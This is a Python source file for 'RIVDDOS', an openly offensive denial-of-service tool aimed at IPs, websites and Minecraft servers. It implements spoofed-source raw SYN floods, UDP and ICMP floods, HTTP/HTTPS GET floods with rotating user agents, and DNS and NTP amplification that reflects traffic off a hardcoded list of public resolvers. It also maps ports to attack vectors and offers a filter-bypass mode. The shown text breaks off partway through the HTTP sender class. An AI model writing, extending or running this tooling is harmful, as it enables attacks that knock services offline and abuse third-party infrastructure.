#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""rivddos.py - RIVDDOS, neon-cyber UDP + TCP SYN + HTTP GET flooder.

    sudo python3 rivddos.py                          # interactive menu
    sudo python3 rivddos.py -t example.com -m syn -p 80 -y
    sudo python3 rivddos.py -t hypixel.net -m syn -y  # SRV is resolved for you
    sudo python3 rivddos.py -t example.com -m http -p 443 -y  # application layer

Targets can be a raw IP, a website, or a Minecraft server.
No third-party packages: stdlib only.
"""

from __future__ import annotations

import argparse
import json
import multiprocessing as mp
import os
import random
import re
import select
import shutil
import signal
import socket
import ssl
import struct
import sys
import time
import warnings
from threading import Thread


try:
    import termios
    import tty
    HAVE_TTY = True
except ImportError:                                   # Windows
    HAVE_TTY = False

# ------------------------------------------------------------------ tuning --
SEND_BATCH   = 256         # packets per send loop before a stop check
ROTATE       = 100_000     # packets before a socket is reopened
BLOBS        = 128         # UDP payload pool (power of two)
SYN_POOL     = 8192        # pre-built SYN packets per worker (power of two)
SYN_REBUILD  = 8           # rebuild one SYN per N sends
MTU_MAX      = 1472
CPU          = os.cpu_count() or 4
DEFAULT_SIZE = MTU_MAX                          # max payload that avoids frag
DEFAULT_THR  = min(max(CPU * 8, 32), 128)       # 8 per core, floored and capped
DEFAULT_PROC = min(max(CPU, 1), 8)              # one per core, capped
MAX_THR      = 512
HTTP_THR     = min(max(CPU * 4, 16), 64)  # L7 needs workers: a connect blocks a thread
HTTP_PROC    = 1                          # http is connect-bound, not CPU-bound
POOL_DEF     = min(max(CPU // 2, 4), 16)  # sockets per worker - the kernel drains N at once
POOL_MAX     = 32
ICMP_POOL    = 4096
DLIST        = 64                         # targets ring for the amplification modes
MIXED_SLOTS  = 2                          # slots per worker when udp/syn share the worker
MAX_PROC     = 64
DEFAULT_BUF  = 8 << 20
TCP_OPTS     = bytes((2, 4, 0x05, 0xB4, 1, 1, 3, 3, 7, 4, 2, 1))
SYN_FLAGS    = 0x02
MC_PORT      = 25565
PROTO        = 767
HTTP_PORT    = 80
HTTP_POOL    = 512         # pre-built GET requests per worker (power of two)
HTTP_BATCH   = 48          # requests per pump before a stop check
HTTP_SLOTS   = 8           # parallel handshakes per worker - no single peer stalls us
HTTP_TIMEOUT = 0.25        # per-slot connect/read guard, overridable with --timeout
TLS_PORTS    = (443, 8443, 9443, 2053, 2083, 2087, 2096, 2098)
MIN_TLS_TIMEOUT = 1.2      # floor for TLS - a handshake is not one packet
RCVBUF       = 1 << 19     # response buffer, drained so the peer never blocks us
HOST_NAME    = None        # Host header for the http vector, set from the domain

UAS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like "
    "Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like "
    "Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "curl/8.9.1",
    "python-requests/2.32.3",
)

PATHS = (
    "/", "/index.html", "/index.php", "/home", "/login", "/search", "/api",
    "/api/v1/status", "/assets/app.js", "/assets/main.css", "/robots.txt",
    "/sitemap.xml", "/favicon.ico", "/static/js/bundle.js", "/graphql",
)

# ----------------------------------------------------------- port knowledge --
# Every entry is (service, layer, suggested vector). L7 = application layer,
# L4 = transport layer. The suggestion preselects the vector menu entry.
PORT_INFO = {
    21:    ("FTP", "L7", "syn"),
    22:    ("SSH", "L4", "syn"),
    23:    ("Telnet", "L4", "syn"),
    25:    ("SMTP", "L7", "syn"),
    53:    ("DNS", "L4", "dns"),
    80:    ("HTTP", "L7", "http"),
    110:   ("POP3", "L7", "syn"),
    123:   ("NTP", "L4", "ntp"),
    143:   ("IMAP", "L7", "syn"),
    443:   ("HTTPS / TLS", "L7", "http"),
    445:   ("SMB", "L4", "syn"),
    993:   ("IMAPS", "L7", "syn"),
    1433:  ("MSSQL", "L4", "syn"),
    3306:  ("MySQL", "L4", "syn"),
    3389:  ("RDP", "L4", "syn"),
    5060:  ("SIP / VoIP", "L4/L7", "udp"),
    5432:  ("PostgreSQL", "L4", "syn"),
    6379:  ("Redis", "L4", "syn"),
    8080:  ("HTTP alternate", "L7", "http"),
    8443:  ("HTTPS alternate", "L7", "http"),
    11211: ("memcached", "L4", "udp"),
    27015: ("Source engine", "L4", "udp"),
    27017: ("MongoDB", "L4", "syn"),
    19132: ("Minecraft Bedrock", "L4", "udp"),
    25565: ("Minecraft Java", "L4/L7", "udp"),
}

MODE_ORDER = ("udp", "bypass", "syn", "http", "dns", "ntp", "icmp", "both", "all")

VECTOR_HELP = (
    ("udp",    "L4",    "raw volume - games 25565 / 27015, VoIP 3478, DNS 53, memcached"),
    ("bypass", "L4",    "same volume, random port each packet - slips past port filters"),
    ("syn",    "L4",    "connection table - any TCP service: 22, 80, 443, 3306, 3389"),
    ("http",   "L7",    "application layer - web only: 80, 8080, https on 443"),
    ("dns",    "L4",    "DNS amplification - a resolver with recursion open answers big"),
    ("ntp",    "L4",    "NTP monlist amplification - old time servers, 123"),
    ("icmp",   "L3",    "ping echo flood - tiny, cheap, hits any host at all"),
    ("both",   "L4",    "udp + syn together - game servers and mixed stacks"),
    ("all",    "L4+L7", "every volume vector at once - a target you know nothing about"),
)


def suggest_mode(port):
    """Preselect a vector from the port, not from guesswork."""
    if not port:
        return "udp"
    if port == 53:
        return "dns"
    if port == 123:
        return "ntp"
    info = PORT_INFO.get(port)
    return info[2] if info else "syn"


def port_help(port):
    """Port explainer - stays visible until the vector is picked, then cleared."""
    print()
    if not port:
        panel("PORT  ·  all ports", [
            ("range", paint("1 - 65535", WHITE)),
            ("layer", paint("L4", PURP)),
            ("suggested", paint("udp", PINK)),
        ], foot=[paint("syn also covers every port · http still needs 80 or 443", DIM)])
        note("the whole range is noisy - a single port usually hits harder")
        return
    info = PORT_INFO.get(port)
    if info is None:
        panel("PORT  ·  unknown", [
            ("port", paint(str(port), WHITE)),
            ("layer", paint("L4", PURP)),
            ("suggested", paint("syn", PINK)),
        ], foot=[paint("no known service - L7 vectors have nothing to talk to", DIM)])
        warn(f"port {port} is not a well-known service - udp / syn are the safe pick")
        return
    svc, layer, fit = info
    panel("PORT  ·  service", [
        ("port", paint(str(port), WHITE)),
        ("service", paint(svc, CYAN)),
        ("layer", paint(layer, PURP)),
        ("suggested", paint(fit, PINK)),
    ])
    note(f"{svc} is a {layer} service · {fit} is preselected, move with arrows to change")


ESC   = "\x1b["
RESET = ESC + "0m"
EL    = ESC + "2K"
ANSI_RE = re.compile(r"\x1b\[[0-9;]*m")

CYAN  = (0, 229, 255)
BLUE  = (41, 121, 255)
PURP  = (177, 75, 255)
PINK  = (255, 60, 172)
GREY  = (124, 138, 170)
DIM   = (62, 74, 104)
WHITE = (234, 240, 255)
RED   = (255, 72, 92)


def _fg(c):
    return f"{ESC}38;2;{c[0]};{c[1]};{c[2]}m"


def paint(t, c):
    return f"{_fg(c)}{t}{RESET}"


def grad(t, a=CYAN, b=PINK):
    n = max(len(t) - 1, 1)
    out = []
    for i, ch in enumerate(t):
        f = i / n
        out.append(f"{_fg(tuple(round(a[k] + (b[k] - a[k]) * f) for k in range(3)))}{ch}")
    return "".join(out) + RESET


def vlen(s):
    return len(ANSI_RE.sub("", s))


def width():
    return max(min(shutil.get_terminal_size().columns - 3, 76), 48)


BANNER = r"""
██████╗ ██╗██╗   ██╗██████╗ ██████╗  ██████╗ ███████╗
██╔══██╗██║██║   ██║██╔══██╗██╔══██╗██╔═══██╗██╔════╝
██████╔╝██║██║   ██║██║  ██║██║  ██║██║   ██║███████╗
██╔══██╗██║╚██╗ ██╔╝██║  ██║██║  ██║██║   ██║╚════██║
██║  ██║██║ ╚████╔╝ ██████╔╝██████╔╝╚██████╔╝███████║
╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝"""

TITLE = ["R I V D D O S", "u d p  +  s y n  +  h t t p   f l o o d e r"]


# --------------------------------------------------------------- ui basics --
def line(t=""):
    print("  " + t)


def panel(title, rows, color=BLUE, foot=None):
    w = width()
    out = [paint("╭─ ", color) + paint(title, CYAN) + paint(" " + "─" * max(w - vlen(title) - 5, 0) + "╮", color)]
    for label, value in rows:
        gap = " " * max(w - 4 - vlen(label) - vlen(value), 1)
        out.append(f"{paint('│', color)} {paint(label, GREY)}{gap}{value} {paint('│', color)}")
    if foot:
        out.append(paint("├" + "─" * (w - 1) + "┤", color))
        for f in foot:
            out.append(f"{paint('│', color)} {f}{' ' * max(w - 4 - vlen(f), 1)} {paint('│', color)}")
    out.append(paint("╰" + "─" * (w - 1) + "╯", color))
    for l in out:
        print("  " + l)


def note(msg):
    print("  " + paint("◆ ", DIM) + paint(msg, GREY))


def warn(msg):
    print("  " + paint("▲ ", PINK) + paint(msg, PINK))


def die(msg):
    print()
    print("  " + paint("✖ ", RED) + paint(msg, RED))
    print()
    raise SystemExit(1)


def header():
    os.system("clear" if os.name != "nt" else "cls")
    print()
    for l in BANNER.strip("\n").split("\n"):
        print(grad(l, BLUE, PINK))
    print("  " + grad(TITLE[0], CYAN, PURP))
    print("  " + paint(TITLE[1], GREY) + paint("   ·   neon edition", DIM))
    print()


def _getch():
    fd = sys.stdin.fileno()
    old = termios.tcgetattr(fd)
    try:
        tty.setraw(fd)
        ch = sys.stdin.read(1)
        if ch == "\x1b":
            r, _, _ = select.select([sys.stdin], [], [], 0.03)
            if r:
                ch += sys.stdin.read(2)
        return ch
    finally:
        termios.tcsetattr(fd, termios.TCSADRAIN, old)


def menu(title, options, hint="↑ ↓  move   ·   enter  select   ·   esc  back", start=0):
    """Arrow-key menu. options: list of (label, description)."""
    if not HAVE_TTY or not sys.stdin.isatty():
        line(paint(title, CYAN))
        for i, (label, desc) in enumerate(options, 1):
            line(paint(f"  {i}. ", DIM) + paint(label, WHITE) + paint("  " + desc, GREY))
        while True:
            raw = input("  " + paint("› ", CYAN)).strip()
            if raw.isdigit() and 1 <= int(raw) <= len(options):
                return int(raw) - 1

    sel = min(max(start, 0), len(options) - 1)
    line(paint(title, CYAN) + paint("   " + hint, DIM))
    print()
    for _ in options:
        print()
    first = True
    while True:
        if not first:
            sys.stdout.write(f"{ESC}{len(options)}A")
        first = False
        for i, (label, desc) in enumerate(options):
            if i == sel:
                sys.stdout.write("\r" + EL + "  " + paint("▸ ", CYAN) + paint(label, WHITE)
                                 + paint("   " + desc, GREY) + "\n")
            else:
                sys.stdout.write("\r" + EL + "  " + paint("  " + label, GREY) + paint("   " + desc, DIM) + "\n")
        sys.stdout.flush()
        k = _getch()
        if k in ("\x1b[A", "k"):
            sel = (sel - 1) % len(options)
        elif k in ("\x1b[B", "j", "\t"):
            sel = (sel + 1) % len(options)
        elif k in ("\r", "\n", " "):
            print()
            return sel
        elif k == "\x1b":
            print()
            return -1
        elif k.isdigit() and 1 <= int(k) <= len(options):
            print()
            return int(k) - 1


def ask(prompt, default=None, unit=""):
    d = paint(f"  [{default}{unit}]", DIM) if default not in (None, "") else ""
    sys.stdout.write("  " + paint("› ", CYAN) + paint(prompt, WHITE) + d + "  ")
    sys.stdout.flush()
    try:
        raw = input().strip()
    except EOFError:                                  # piped input, no tty
        return default if default is not None else ""
    return default if raw == "" else raw


def ask_int(prompt, default, lo=0, hi=0, unit=""):
    """Enter keeps the default. Anything else is validated and re-asked."""
    while True:
        raw = ask(prompt, default, unit)
        try:
            v = int(raw)
        except (TypeError, ValueError):
            warn(f"whole number {lo}..{hi or 'inf'} - enter keeps {default}")
            continue
        if v < lo or (hi and v > hi):
            warn(f"out of range {lo}..{hi or 'inf'} - enter keeps {default}")
            continue
        return v


def is_root():
    if os.name == "nt":
        try:
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            return False
    g = getattr(os, "geteuid", None)
    return bool(g and g() == 0)


def can_raw():
    """Really try it - elevation alone does not guarantee a raw socket."""
    if not is_root():
        return False
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    except OSError:
        return False
    s.close()
    return True


# ----------------------------------------------------------------- helpers --
def csum16(buf):
    s = sum(struct.unpack("!%dH" % (len(buf) // 2), buf))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def is_ipv4(s):
    p = s.split(".")
    return len(p) == 4 and all(x.isdigit() and 0 <= int(x) <= 255 for x in p)


def resolve(host):
    try:
        return socket.gethostbyname(host)
    except OSError:
        die(f"cannot resolve {host}")


def local_ip(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return socket.inet_aton(s.getsockname()[0])
    finally:
        s.close()


def parse_prefix(raw):
    parts = [p for p in raw.split(".") if p]
    if not 1 <= len(parts) <= 3:
        die("prefix must be 1 to 3 octets, e.g. 10.0.0")
    try:
        octets = [int(p) for p in parts]
    except ValueError:
        die("bad prefix")
    if any(not 0 <= o <= 255 for o in octets):
        die("octet out of range")
    while len(octets) < 3:
        octets.append(0)
    return bytes(octets)


def varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out += bytes((b | 0x80,))
        else:
            return out + bytes((b,))


class _Reader:
    def __init__(self, s):
        self.s, self.buf = s, b""

    def read(self, n):
        while len(self.buf) < n:
            c = self.s.recv(4096)
            if not c:
                raise OSError("closed")
            self.buf += c
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def rv(self):
        num = shift = 0
        while True:
            b = self.read(1)[0]
            num |= (b & 0x7F) << shift
            if not b & 0x80:
                return num
            shift += 7


def mc_status(host, port, timeout=3.0):
    s = socket.create_connection((host, port), timeout)
    try:
        s.settimeout(timeout)
        hn = host.encode()
        hs = (varint(0) + varint(PROTO) + varint(len(hn)) + hn
              + struct.pack("!H", port) + varint(1))
        s.sendall(varint(len(hs)) + hs)
        s.sendall(varint(1) + varint(0))
        t0 = time.perf_counter()
        r = _Reader(s)
        r.rv()
        r.rv()
        data = r.read(r.rv())
        return json.loads(data.decode("utf-8", "replace")), (time.perf_counter() - t0) * 1000
    finally:
        s.close()


def flat_motd(d):
    if isinstance(d, str):
        return d
    if not isinstance(d, dict):
        return ""
    return d.get("text", "") + "".join(flat_motd(e) for e in d.get("extra", []))


def tcp_probe(host, ports):
    for p in ports:
        t0 = time.perf_counter()
        try:
            s = socket.create_connection((host, p), 2.0)
            s.close()
            return p, (time.perf_counter() - t0) * 1000
        except OSError:
            continue
    return None, None


def _ns():
    out = []
    try:
        with open("/etc/resolv.conf") as f:
            for l in f:
                if l.startswith("nameserver"):
                    out.append(l.split()[1])
    except OSError:
        pass
    return out or ["1.1.1.1"]


def _skip(data, o):
    while True:
        l = data[o]
        if l & 0xC0 == 0xC0:
            return o + 2
        if l == 0:
            return o + 1
        o += 1 + l


def _name(data, o):
    parts = []
    while True:
        l = data[o]
        if l == 0:
            return ".".join(parts)
        if l & 0xC0 == 0xC0:
            return ".".join(parts + [_name(data, ((l & 0x3F) << 8) | data[o + 1])])
        parts.append(data[o + 1:o + 1 + l].decode("ascii", "replace"))
        o += 1 + l


def srv_lookup(name):
    q = (b"\x12\x34\x01\x00\x00\x01" + b"\x00\x00" * 3
         + b"".join(bytes((len(p),)) + p.encode() for p in ["_minecraft", "_tcp"] + name.split(".") if p)
         + b"\x00" + struct.pack("!HH", 33, 1))
    data = None
    for ns in _ns():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(2.0)
            s.sendto(q, (ns, 53))
            data = s.recvfrom(2048)[0]
            s.close()
            break
        except OSError:
            continue
    if not data:
        return []
    try:
        qd, an = struct.unpack("!HH", data[4:8])
        off = 12
        for _ in range(qd):
            off = _skip(data, off) + 4
        found = []
        for _ in range(an):
            off = _skip(data, off)
            rtype, _, _, rdlen = struct.unpack("!HHIH", data[off:off + 10])
            body = off + 10
            if rtype == 33 and rdlen >= 7:
                pr, wt, pt = struct.unpack("!HHH", data[body:body + 6])
                found.append((pr, -wt, pt, _name(data, body + 6)))
            off = body + rdlen
        found.sort()
        return [f for f in found if f[3].strip(".")]
    except (struct.error, IndexError):
        return []


# ----------------------------------------------------------------- senders --
class Sender:
    """Common plumbing: a pool of sockets, built once, used round-robin.

    A single socket serialises on its own send queue; a pool is what the stack
    can drain in parallel and it is the whole point of the engine. Nothing in
    the hot loop waits - a full buffer raises BlockingIOError and the packet is
    counted, so the worker never stalls on the kernel.
    """
    syn = False
    http = False
    sndbuf = DEFAULT_BUF

    def __init__(self, socks):
        self.n = 0
        self.si = 0
        self.dead = 0
        self.count = max(1, min(int(socks or POOL_DEF), POOL_MAX))
        self.socks = []

    def _mk(self):
        raise NotImplementedError

    def open(self):
        self.close()
        for _ in range(self.count):
            try:
                self.socks.append(self._mk())
            except OSError:
                self.dead += 1
                break
        return bool(self.socks)

    def close(self):
        for s in self.socks:
            if s is None:
                continue
            try:
                s.close()
            except OSError:
                pass
        self.socks = []

    def _swap(self, i):
        """Replace one broken socket, keeping the pool the same size."""
        try:
            self.socks[i].close()
        except (OSError, AttributeError):
            pass
        try:
            self.socks[i] = self._mk()
        except OSError:
            self.dead += 1
            self.socks[i] = None

    def burst(self, n):
        raise NotImplementedError


class UdpSender(Sender):
    def __init__(self, ip, port, size, seed, sndbuf, socks, bypass=False):
        super().__init__(socks)
        self.rng = random.Random(seed)
        self.ip, self.port, self.size, self.sndbuf = ip, port, size, sndbuf
        self.bypass = bypass
        self.idx = 0
        self.pool = [self._blob() for _ in range(BLOBS)]
        self.ports = None
        if port is None and not bypass:
            self.ports = list(range(1, 65536))
            self.rng.shuffle(self.ports)

    def _blob(self):
        return os.urandom(self.size or self.rng.randint(1, MTU_MAX))

    def _mk(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setblocking(False)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, self.sndbuf)
        except OSError:
            pass
        return s

    def _dst(self):
        if self.bypass:
            return (self.ip, self.rng.randint(1, 65535))
        ports = self.ports
        if ports is not None:
            self.idx += 1
            if self.idx >= len(ports):
                self.idx = 0
            return (self.ip, ports[self.idx])
        return (self.ip, self.port)

    def burst(self, n):
        if not self.socks and not self.open():
            return 0, 0, 1
        socks, mask = self.socks, BLOBS - 1
        b = p = e = 0
        for _ in range(n):
            self.n += 1
            data = self.pool[self.n & mask]
            self.si += 1
            if self.si >= len(socks):
                self.si = 0
            sock = socks[self.si]
            if sock is None:
                e += 1
                continue
            try:
                sock.sendto(data, self._dst())
                b += len(data)
                p += 1
            except BlockingIOError:
                e += 1
            except OSError:
                e += 1
                self._swap(self.si)
            if not self.n & 8191:
                self.pool[self.n & mask] = self._blob()
        if not self.n % ROTATE:
            self.open()
        return b, p, e


class SynSender(Sender):
    syn = True

    def __init__(self, ip, port, seed, sndbuf, src_mode, prefix, local, socks):
        super().__init__(socks)
        self.rng = random.Random(seed)
        self.dst = socket.inet_aton(ip)
        self.addr = (ip, 0)
        self.dport = port
        self.sndbuf = sndbuf
        self.src_mode, self.prefix, self.local = src_mode, prefix, local
        self.idx = 0
        self.pool = [self._build() for _ in range(SYN_POOL)]

    def _src(self):
        if self.prefix is not None:
            return self.prefix + bytes((self.rng.randint(0, 255),))
        if self.src_mode == "local" and self.local is not None:
            return self.local
        r = self.rng.randint
        return bytes((r(1, 223), r(0, 255), r(0, 255), r(0, 255)))

    def _build(self):
        r = self.rng
        sport = r.randint(1024, 65535)
        dport = self.dport or r.randint(1, 65535)
        src = self._src()
        tcp = struct.pack("!HHIIBBHHH", sport, dport, r.getrandbits(32), 0, 0x80,
                          SYN_FLAGS, 0xFFFF, 0, 0) + TCP_OPTS
        pseudo = src + self.dst + b"\x00\x06" + struct.pack("!H", len(tcp))
        tcp = tcp[:16] + struct.pack("!H", csum16(pseudo + tcp)) + tcp[18:]
        iph = struct.pack("!BBHHHBBH", 0x45, 0, 20 + len(tcp), r.getrandbits(16),
                          0x4000, 64, socket.IPPROTO_TCP, 0) + src + self.dst
        iph = iph[:10] + struct.pack("!H", csum16(iph)) + iph[12:]
        return iph + tcp

    def _mk(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, self.sndbuf)
        except OSError:
            pass
        if os.name == "nt":
            # Windows refuses to send on an unbound raw socket
            try:
                s.bind((socket.inet_ntoa(self.local) if self.local
                        else socket.inet_ntoa(local_ip(self.addr[0])), 0))
            except OSError:
                pass
        return s

    def burst(self, n):
        if not self.socks and not self.open():
            return 0, 0, 1
        socks, mask = self.socks, SYN_POOL - 1
        b = p = e = 0
        for _ in range(n):
            self.n += 1
            self.idx = (self.idx + 1) & mask
            data = self.pool[self.idx]
            self.si += 1
            if self.si >= len(socks):
                self.si = 0
            sock = socks[self.si]
            if sock is None:
                e += 1
                continue
            try:
                sock.sendto(data, self.addr)
                b += len(data)
                p += 1
            except BlockingIOError:
                e += 1
            except OSError:
                e += 1
                self._swap(self.si)
            if not self.n % SYN_REBUILD:
                self.pool[self.idx] = self._build()
        if not self.n % ROTATE:
            self.open()
        return b, p, e


class IcmpSender(Sender):
    """ICMP echo - cheapest thing that reaches any host, raw socket needed."""

    def __init__(self, ip, seed, sndbuf, socks):
        super().__init__(socks)
        self.rng = random.Random(seed)
        self.addr = (ip, 0)
        self.sndbuf = sndbuf
        self.pid = os.getpid() & 0xFFFF
        self.idx = 0
        self.pool = [self._build() for _ in range(ICMP_POOL)]

    def _build(self):
        r = self.rng
        seq = r.getrandbits(16)
        pay = os.urandom(r.randint(24, 96))
        data = struct.pack("!BBHHH", 8, 0, 0, self.pid, seq) + pay
        ck = csum16(data + (b"\x00" if len(data) & 1 else b""))
        return struct.pack("!BBHHH", 8, 0, ck, self.pid, seq) + pay

    def _mk(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, self.sndbuf)
        except OSError:
            pass
        if os.name == "nt":
            try:
                s.bind(("", 0))
            except OSError:
                pass
        return s

    def burst(self, n):
        if not self.socks and not self.open():
            return 0, 0, 1
        socks, mask = self.socks, ICMP_POOL - 1
        b = p = e = 0
        for _ in range(n):
            self.n += 1
            self.idx = (self.idx + 1) & mask
            data = self.pool[self.idx]
            self.si += 1
            if self.si >= len(socks):
                self.si = 0
            sock = socks[self.si]
            if sock is None:
                e += 1
                continue
            try:
                sock.sendto(data, self.addr)
                b += len(data)
                p += 1
            except BlockingIOError:
                e += 1
            except OSError:
                e += 1
                self._swap(self.si)
            if not self.n % 4096:
                self.pool[self.idx] = self._build()
        if not self.n % ROTATE:
            self.open()
        return b, p, e


REFLECTORS = ("8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9",
              "208.67.222.222", "208.67.220.220", "64.6.64.6", "74.82.42.42",
              "156.154.70.1", "156.154.71.1", "84.200.69.80", "8.26.56.26",
              "77.88.8.8", "76.76.2.0", "185.228.168.9", "94.140.14.14")

DNS_DOMAINS = ("google.com", "facebook.com", "amazon.com", "cloudflare.com",
               "microsoft.com", "apple.com", "github.com", "youtube.com",
               "wikipedia.org", "netflix.com", "instagram.com", "twitch.tv")


class AmpSender(Sender):
    """DNS / NTP amplification.

    Small query out, big answer in - the answer is what eats the target's
    uplink. Sent to a public resolver by default, or straight at the target
    when the target itself is the resolver (`to_target`).
    """

    def __init__(self, ip, port, seed, sndbuf, socks, proto, to_target=False):
        super().__init__(socks)
        self.rng = random.Random(seed)
        self.proto = proto
        self.sndbuf = sndbuf
        self.dport = port or (53 if proto == "dns" else 123)
        self.targets = [ip] if to_target else list(REFLECTORS)
        self.idx = 0
        if proto == "dns":
            self.pool = [self._query() for _ in range(DLIST)]
        else:
            self.pool = [b"\x17\x00\x03\x2a" + b"\x00" * 228]

    def _query(self):
        r = self.rng
        name = f"{r.getrandbits(24):x}.{r.choice(DOMAINS)}"
        pkt = struct.pack("!HHHHHH", r.getrandbits(16), 0x0100, 1, 0, 0, 0)
        for part in name.split("."):
            pkt += bytes((len(part),)) + part.encode()
        return pkt + b"\x00" + struct.pack("!HH", 255, 1)   # ANY

    def _mk(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setblocking(False)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, self.sndbuf)
        except OSError:
            pass
        return s

    def burst(self, n):
        if not self.socks and not self.open():
            return 0, 0, 1
        socks, mask = self.socks, len(self.pool) - 1
        tg, rng = self.targets, self.rng
        b = p = e = 0
        for _ in range(n):
            self.n += 1
            if len(tg) > 1:
                dst = (tg[rng.randrange(len(tg))], self.dport)
            else:
                dst = (tg[0], self.dport)
            data = self.pool[self.n & mask]
            self.si += 1
            if self.si >= len(socks):
                self.si = 0
            sock = socks[self.si]
            if sock is None:
                e += 1
                continue
            try:
                sock.sendto(data, dst)
                b += len(data)
                p += 1
            except BlockingIOError:
                e += 1
            except OSError:
                e += 1
                self._swap(self.si)
        if not self.n % 4096 and mask:
            self.pool[self.n & mask] = self._query()
        if not self.n % ROTATE:
            self.open()
        return b, p, e


class HttpSender(Sender):
    """L7 GET flood over HTTP or HTTPS - blocking sockets, no select().

    A blocking connect/send in its own thread is the fastest thing stdlib
    offers: no readiness round trip, no per-request bookkeeping. The pool
    keeps several handshakes in flight so one slow peer does not brake the
    worker. Every request writes the counters immediately, so a stall shows
    on screen inside a second.
    """

    http = True

    def __init__(self, ip, port, seed, keepalive, host=None, tls=False, ctr=None,
                 timeout=HTTP_TIMEOUT, slots=HTTP_SLOTS):
        super().__init__(slots)
        self.rng = random.Random(seed)
        self.addr = (ip, port or (TLS_PORTS[0] if tls else HTTP_PORT))
        self.port = self.addr[1]
        self.host = host or ip
        self.keepalive = keepalive
        self.tls = tls
        self.ctr = ctr
        # a TLS handshake needs a real round trip, plain gets the tight guard
        self.timeout = max(timeout, MIN_TLS_TIMEOUT) if tls else timeout
        self.reconn = 0
        self.pool = [self._req() for _ in range(HTTP_POOL)]
        self.drain = min(self.timeout, 0.6)
        self.sni = self.host if not is_ipv4(self.host) else None
        self.ctx = None
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            try:
                ctx.set_ciphers("DEFAULT:@SECLEVEL=1")
            except ssl.SSLError:
                pass
            self.ctx = ctx

    def _req(self):
        r = self.rng
        bare = self.port == HTTP_PORT or self.port in TLS_PORTS
        host = self.host if bare else f"{self.host}:{self.port}"
        path = r.choice(PATHS)
        if r.random() < 0.7:
            path += f"?q={r.getrandbits(40):x}"
        conn = "keep-alive" if self.keepalive else "close"
        return (f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {r.choice(UAS)}\r\n"
                f"Accept: text/html,application/xhtml+xml,*/*;q=0.8\r\n"
                f"Accept-Encoding: gzip, deflate\r\n"
                f"Referer: http://{host}/\r\n"
                f"Connection: {conn}\r\n\r\n").encode("latin-1", "replace")

    def _mk(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(self.timeout)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, RCVBUF)
        except OSError:
            pass
        s.connect(self.addr)
        if self.tls:
            s = self.ctx.wrap_socket(s, server_hostname=self.sni)
            s.settimeout(self.timeout)
        return s

    def _drop(self, i):
        try:
            self.socks[i].close()
        except (OSError, AttributeError):
            pass
        self.socks[i] = None

    def burst(self, n):
        if not self.socks and not self.open():
            self.ctr.add(0, 0, 1, False, True)
            return
        pool, keep, ctr = self.pool, self.keepalive, self.ctr
        b = p = e = t = 0
        for _ in range(n):
            while len(self.socks) < self.count:
                self.socks.append(None)
            self.si += 1
            if self.si >= self.count:
                self.si = 0
            i = self.si
            sock = self.socks[i]
            if sock is None:
                try:
                    sock = self.socks[i] = self._mk()
                except socket.timeout:
                    t += 1
                    continue
                except OSError:
                    e += 1
                    continue
            self.n += 1
            data = pool[self.n & (HTTP_POOL - 1)]
            try:
                sock.sendall(data)
                b += len(data)
                p += 1
                if not keep:
                    # read the first byte back, then close cleanly - closing on
                    # unread data makes the peer see an RST instead of a reply
                    sock.settimeout(self.drain)
                    try:
                        sock.recv(1024)
                    except OSError:
                        pass
                    self._drop(i)
                    self.reconn += 1
            except socket.timeout:
                t += 1
                self._drop(i)
            except OSError:
                e += 1
                self._drop(i)
